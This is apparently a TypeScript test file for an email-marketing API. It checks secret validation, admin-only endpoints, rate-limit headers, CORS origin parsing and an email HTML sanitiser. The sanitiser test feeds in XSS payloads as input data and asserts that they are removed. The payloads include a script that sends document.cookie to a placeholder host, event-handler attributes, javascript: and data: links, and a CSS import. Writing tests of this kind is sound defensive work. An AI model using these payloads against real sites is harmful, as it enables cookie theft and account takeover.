import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { UserRole } from '@prisma/client';
import { ZodError } from 'zod';
import { createApp } from '../src/app';
import { DEV_JWT_SECRET, DEV_UNSUBSCRIBE_SECRET, loadEnv, parseCorsOrigins } from '../src/config/env';
import { AuthenticatedRequest, requireRole, signAuthToken } from '../src/middleware/auth';
import { sanitizeEmailHtml } from '../src/services/htmlSanitizer';

test('P0-3: loadEnv enforces strong non-default JWT_SECRET and UNSUBSCRIBE_SECRET in production', () => {
  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
        JWT_SECRET: DEV_JWT_SECRET,
        UNSUBSCRIBE_SECRET: 'very-long-unique-prod-unsub-secret-32chars!',
      }),
    /JWT_SECRET must be explicitly configured/
  );

  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
        JWT_SECRET: 'very-long-unique-prod-jwt-secret-32chars!',
        UNSUBSCRIBE_SECRET: DEV_UNSUBSCRIBE_SECRET,
      }),
    /UNSUBSCRIBE_SECRET must be explicitly configured/
  );

  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
      }),
    /JWT_SECRET must be explicitly configured/
  );

  const safeProd = loadEnv({
    NODE_ENV: 'production',
    EMAIL_MODE: 'production',
    JWT_SECRET: 'very-long-unique-prod-jwt-secret-32chars!',
    UNSUBSCRIBE_SECRET: 'very-long-unique-prod-unsub-secret-32chars!',
  });
  assert.equal(safeProd.NODE_ENV, 'production');
});

test('P0-3: requireRole enforces ADMIN access unit check and blocks MEMBER across protected endpoints + applies rate limits', async () => {
  const middleware = requireRole(UserRole.ADMIN);

  const makeMockRes = () => {
    const out: { statusCode: number; body: unknown } = { statusCode: 200, body: null };
    const res = {
      status(code: number) {
        out.statusCode = code;
        return this;
      },
      json(payload: unknown) {
        out.body = payload;
        return this;
      },
    };
    return { res: res as never, out };
  };

  let nextCalled = false;
  middleware(
    { user: { id: 'u1', email: 'm@e.com', name: 'Member', role: UserRole.MEMBER } } as AuthenticatedRequest,
    makeMockRes().res,
    () => {
      nextCalled = true;
    }
  );
  assert.equal(nextCalled, false);

  const app = createApp();
  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));

  const memberToken = signAuthToken({
    id: 'user-member-1',
    email: 'member@example.com',
    name: 'Team Member',
    role: UserRole.MEMBER,
  });

  try {
    const addr = server.address();
    assert.ok(addr && typeof addr === 'object');
    const baseUrl = `http://127.0.0.1:${addr.port}`;

    const protectedEndpoints: Array<{ method: string; path: string }> = [
      { method: 'POST', path: '/api/campaigns/camp-1/launch' },
      { method: 'POST', path: '/api/campaigns/camp-1/cancel' },
      { method: 'DELETE', path: '/api/campaigns/camp-1' },
      { method: 'POST', path: '/api/automation/runs/run-1/approve' },
      { method: 'POST', path: '/api/automation/runs/run-1/retry' },
      { method: 'POST', path: '/api/automation/runs/run-1/cancel' },
      { method: 'DELETE', path: '/api/suppressions/sup-1' },
      { method: 'DELETE', path: '/api/lists/list-1' },
      { method: 'DELETE', path: '/api/templates/tpl-1' },
    ];

    for (const ep of protectedEndpoints) {
      const res = await fetch(`${baseUrl}${ep.path}`, {
        method: ep.method,
        headers: {
          Authorization: `Bearer ${memberToken}`,
          'Content-Type': 'application/json',
        },
        body: ep.method === 'POST' ? '{}' : undefined,
      });
      assert.equal(res.status, 403, `Expected 403 for MEMBER on ${ep.method} ${ep.path}`);
      const json = (await res.json()) as { error?: { code?: string } };
      assert.equal(json.error?.code, 'FORBIDDEN');
    }

    const authRes = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: '{}',
    });
    assert.equal(authRes.status, 400);
    const authRateLimit = authRes.headers.get('ratelimit') ?? '';
    const authRateLimitPolicy = authRes.headers.get('ratelimit-policy') ?? '';
    assert.match(authRateLimit, /\br=\d+;\s*t=\d+/);
    assert.match(authRateLimitPolicy, /\bq=\d+;\s*w=\d+;\s*pk=:[^:]+:/);
    assert.equal(authRes.headers.get('x-ratelimit-limit'), null);

    const webhookRes = await fetch(`${baseUrl}/api/webhooks/email-events`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: '{}',
    });
    const webhookRateLimit = webhookRes.headers.get('ratelimit') ?? '';
    const webhookRateLimitPolicy = webhookRes.headers.get('ratelimit-policy') ?? '';
    assert.match(webhookRateLimit, /\br=\d+;\s*t=\d+/);
    assert.match(webhookRateLimitPolicy, /\bq=\d+;\s*w=\d+;\s*pk=:[^:]+:/);

    const allowedCorsRes = await fetch(`${baseUrl}/api/health`, {
      method: 'OPTIONS',
      headers: { Origin: 'http://localhost:5173', 'Access-Control-Request-Method': 'GET' },
    });
    assert.equal(allowedCorsRes.headers.get('access-control-allow-origin'), 'http://localhost:5173');

    const disallowedCorsRes = await fetch(`${baseUrl}/api/health`, {
      method: 'OPTIONS',
      headers: { Origin: 'https://evil.example', 'Access-Control-Request-Method': 'GET' },
    });
    assert.equal(disallowedCorsRes.headers.get('access-control-allow-origin'), null);
  } finally {
    await new Promise<void>((resolve, reject) => server.close((err) => (err ? reject(err) : resolve())));
  }
});

test('P0-4: sanitizeEmailHtml removes script/svg/event/javascript XSS payloads while preserving safe email styling and unsubscribe tokens', () => {
  const dirty =
    '<!DOCTYPE html><html><head><style>body{color:#111} @import url("https://evil.test/x.css");</style></head>' +
    '<body onload="alert(1)"><div onclick="alert(1)" style="width:expression(alert(1));color:#222">' +
    '<script>fetch("https://evil.test?c="+document.cookie)</script>' +
    '<svg onload="alert(9)"><circle cx="10" cy="10" r="5" /></svg>' +
    '<iframe src="https://evil.test"></iframe>' +
    '<img src="https://cdn.example.com/logo.png" onerror="alert(2)" alt="Logo" />' +
    '<a href="javascript:alert(3)">Bad Link</a>' +
    '<a href="data:text/html,<script>alert(4)</script>">Bad Data</a>' +
    '<a href="{{unsubscribe_url}}">Unsubscribe</a>' +
    '<a href="{$unsubscribe}">Unsub Alt</a>' +
    '</div></body></html>';

  const clean = sanitizeEmailHtml(dirty);
  assert.equal(/<script/i.test(clean), false);
  assert.equal(/<svg/i.test(clean), false);
  assert.equal(/<iframe/i.test(clean), false);
  assert.equal(/\bonload=|\bonclick=|\bonerror=/i.test(clean), false);
  assert.equal(/javascript:/i.test(clean), false);
  assert.equal(/data:text\/html/i.test(clean), false);
  assert.equal(/@import/i.test(clean), false);
  assert.equal(/expression\(/i.test(clean), false);
  assert.match(clean, /<img[^>]*src="https:\/\/cdn\.example\.com\/logo\.png"/);
  assert.match(clean, /<a[^>]*href="\{\{unsubscribe_url\}\}"/);
  assert.match(clean, /<a[^>]*href="\{\$unsubscribe\}"/);
  assert.match(clean, /color:#222/);
});

test('Issue 4: parseCorsOrigins and loadEnv validate and normalize CORS origins', () => {
  assert.deepEqual(parseCorsOrigins('http://localhost:5173/'), ['http://localhost:5173']);
  assert.deepEqual(
    parseCorsOrigins(' https://app.example.com/ , http://localhost:5173 '),
    ['https://app.example.com', 'http://localhost:5173']
  );

  const invalidOrigins = [
    '',
    '   ',
    ' , ',
    'https://app.example.com,',
    ',https://app.example.com',
    '*',
    'localhost:5173',
    'javascript:alert(1)',
    'ftp://files.example.com',
    'https://app.example.com/login',
    'https://app.example.com?foo=bar',
    'https://app.example.com#section',
    'https://user:pass@app.example.com',
  ];

  for (const invalid of invalidOrigins) {
    assert.throws(() => parseCorsOrigins(invalid), `Expected parseCorsOrigins(${JSON.stringify(invalid)}) to throw`);
    assert.throws(
      () => loadEnv({ CORS_ORIGIN: invalid }),
      (err: unknown) => err instanceof ZodError,
      `Expected loadEnv({ CORS_ORIGIN: ${JSON.stringify(invalid)} }) to throw ZodError`
    );
  }

  const parsedEnv = loadEnv({
    CORS_ORIGIN: 'https://app.example.com/, http://localhost:5173/',
  });
  assert.deepEqual(parseCorsOrigins(parsedEnv.CORS_ORIGIN), [
    'https://app.example.com',
    'http://localhost:5173',
  ]);
});

test('Issue 8: loadEnv trims secrets in schema and validates parsed values consistently', () => {
  const paddedJwt = '   very-long-unique-prod-jwt-secret-32chars!   ';
  const paddedUnsub = '   very-long-unique-prod-unsub-secret-32chars!   ';

  const prodEnv = loadEnv({
    NODE_ENV: 'production',
    EMAIL_MODE: 'production',
    JWT_SECRET: paddedJwt,
    UNSUBSCRIBE_SECRET: paddedUnsub,
  });
  assert.equal(prodEnv.JWT_SECRET, paddedJwt.trim());
  assert.equal(prodEnv.UNSUBSCRIBE_SECRET, paddedUnsub.trim());

  assert.throws(
    () =>
      loadEnv({
        JWT_SECRET: '   too-short   ',
      }),
    (err: unknown) => err instanceof ZodError
  );

  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
        JWT_SECRET: '            short-under-32-chars            ',
        UNSUBSCRIBE_SECRET: paddedUnsub,
      }),
    /JWT_SECRET must be explicitly configured/
  );

  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
        JWT_SECRET: `  ${DEV_JWT_SECRET}  `,
        UNSUBSCRIBE_SECRET: paddedUnsub,
      }),
    /JWT_SECRET must be explicitly configured/
  );

  assert.throws(
    () =>
      loadEnv({
        NODE_ENV: 'production',
        EMAIL_MODE: 'production',
        JWT_SECRET: paddedJwt,
        UNSUBSCRIBE_SECRET: `  ${DEV_UNSUBSCRIBE_SECRET}  `,
      }),
    /UNSUBSCRIBE_SECRET must be explicitly configured/
  );
});
